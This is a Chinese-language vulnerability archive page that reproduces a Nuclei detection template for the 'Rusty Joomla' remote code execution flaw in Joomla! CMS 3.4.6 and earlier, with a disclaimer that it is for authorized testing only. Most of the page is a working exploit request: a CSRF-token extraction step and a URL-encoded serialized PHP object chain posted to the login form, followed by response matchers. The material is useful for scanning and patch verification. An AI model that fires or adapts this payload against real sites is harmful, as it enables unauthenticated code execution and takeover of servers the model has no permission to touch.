---
title: 'rusty-joomla: Joomla! CMS <=3.4.6 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: joomla
product: Joomla! CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/rusty-joomla.yaml
biupoc_url: https://poc.biu.life/ti/Vd7wN-jOHlgMHBClvnYPMy_fBBeLg54LaDVkSTFqX4Q_oR4ZD7ZJHO2nWTiEdhlqzzkQd-03_NcjleQb0qyVOghRqIMAZCHHyehxFx0
references:
- https://www.exploit-db.com/exploits/47524
- https://github.com/momika233/Joomla-3.4.6-RCE
- https://1day.dev/notes/Rusty-Joomla-Remote-Code-Execution/
- https://www.sangfor.com/blog/cybersecurity/alert-joomla-346-remote-code-execution-vulnerability
- https://www.exploit-db.com/exploits/47465
- https://github.com/parzel/rusty-joomla-rce
- https://www.hacktivesecurity.com/blog/2019/10/03/rusty-joomla-rce/
- https://docs.escape.tech/documentation/reference/vulnerabilities/rusty_joomla/
- https://blog.hacktivesecurity.com/index.php?controller=post&action=view&id_post=41
- https://github.com/kiks7/rusty_joomla_rce
---

# rusty-joomla: Joomla! CMS <=3.4.6 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Vd7wN-jOHlgMHBClvnYPMy_fBBeLg54LaDVkSTFqX4Q_oR4ZD7ZJHO2nWTiEdhlqzzkQd-03_NcjleQb0qyVOghRqIMAZCHHyehxFx0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Joomla! CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Joomla! CMS 3.0.0 through the 3.4.6 release contains an unauthenticated PHP object injection that leads to remote code execution.

## PoC

```yaml
id: rusty-joomla

info:
  name: Joomla! CMS <=3.4.6 - Remote Code Execution
  author: leovalcante,kiks7
  severity: critical
  description: |
    Joomla! CMS 3.0.0 through the 3.4.6 release contains an unauthenticated PHP object injection that leads to remote code execution.
  reference:
    - https://blog.hacktivesecurity.com/index.php/2019/10/03/rusty-joomla-rce/
    - https://github.com/kiks7/rusty_joomla_rce
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-94,CWE-502
  metadata:
    max-request: 2
  tags: joomla,rce,unauth,php,cms,objectinjection,vuln

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username=%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0&password=AAA%22%3Bs%3A11%3A%22maonnalezzo%22%3BO%3A21%3A%22JDatabaseDriverMysqli%22%3A3%3A%7Bs%3A4%3A%22%5C0%5C0%5C0a%22%3BO%3A17%3A%22JSimplepieFactory%22%3A0%3A%7B%7Ds%3A21%3A%22%5C0%5C0%5C0disconnectHandlers%22%3Ba%3A1%3A%7Bi%3A0%3Ba%3A2%3A%7Bi%3A0%3BO%3A9%3A%22SimplePie%22%3A5%3A%7Bs%3A8%3A%22sanitize%22%3BO%3A20%3A%22JDatabaseDriverMysql%22%3A0%3A%7B%7Ds%3A5%3A%22cache%22%3Bb%3A1%3Bs%3A19%3A%22cache_name_function%22%3Bs%3A7%3A%22print_r%22%3Bs%3A10%3A%22javascript%22%3Bi%3A9999%3Bs%3A8%3A%22feed_url%22%3Bs%3A40%3A%22http%3A%2F%2Frusty.jooml%2F%3Bpkwxhxqxmdkkmscotwvh%22%3B%7Di%3A1%3Bs%3A4%3A%22init%22%3B%7D%7Ds%3A13%3A%22%5C0%5C0%5C0connection%22%3Bi%3A1%3B%7Ds%3A6%3A%22return%22%3Bs%3A102%3A&option=com_users&task=user.login&{{csrf}}=1

    host-redirects: true
    max-redirects: 2

    extractors:
      - type: regex
        name: csrf
        part: body
        group: 1
        regex:
          - "<input type=\"hidden\" name=\"([0-9a-z]{32})\" value=\"1\""
        internal: true
    matchers:
      - type: word
        part: body
        words:
          - "http://rusty.jooml/;pkwxhxqxmdkkmscotwvh"
          - "Failed to decode session object"
        condition: and
# digest: 490a00463044022064886784a005089b98d0fd1896c7427d28416512cdad396f3dccfe278272e69702206c769364c04c9fc3d344ae9798592fd9e1eda3f10e23fcf46ebaa9a5a413f68c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_rusty-joomla-joomla-cms-3-4-6-remote-code-execution.yaml`](../../pocs/2025/2025_rusty-joomla-joomla-cms-3-4-6-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/rusty-joomla.yaml
- https://www.exploit-db.com/exploits/47524
- https://github.com/momika233/Joomla-3.4.6-RCE
- https://1day.dev/notes/Rusty-Joomla-Remote-Code-Execution/
- https://www.sangfor.com/blog/cybersecurity/alert-joomla-346-remote-code-execution-vulnerability
- https://www.exploit-db.com/exploits/47465
- https://github.com/parzel/rusty-joomla-rce
- https://www.hacktivesecurity.com/blog/2019/10/03/rusty-joomla-rce/
- https://docs.escape.tech/documentation/reference/vulnerabilities/rusty_joomla/
- https://blog.hacktivesecurity.com/index.php?controller=post&action=view&id_post=41
- https://github.com/kiks7/rusty_joomla_rce
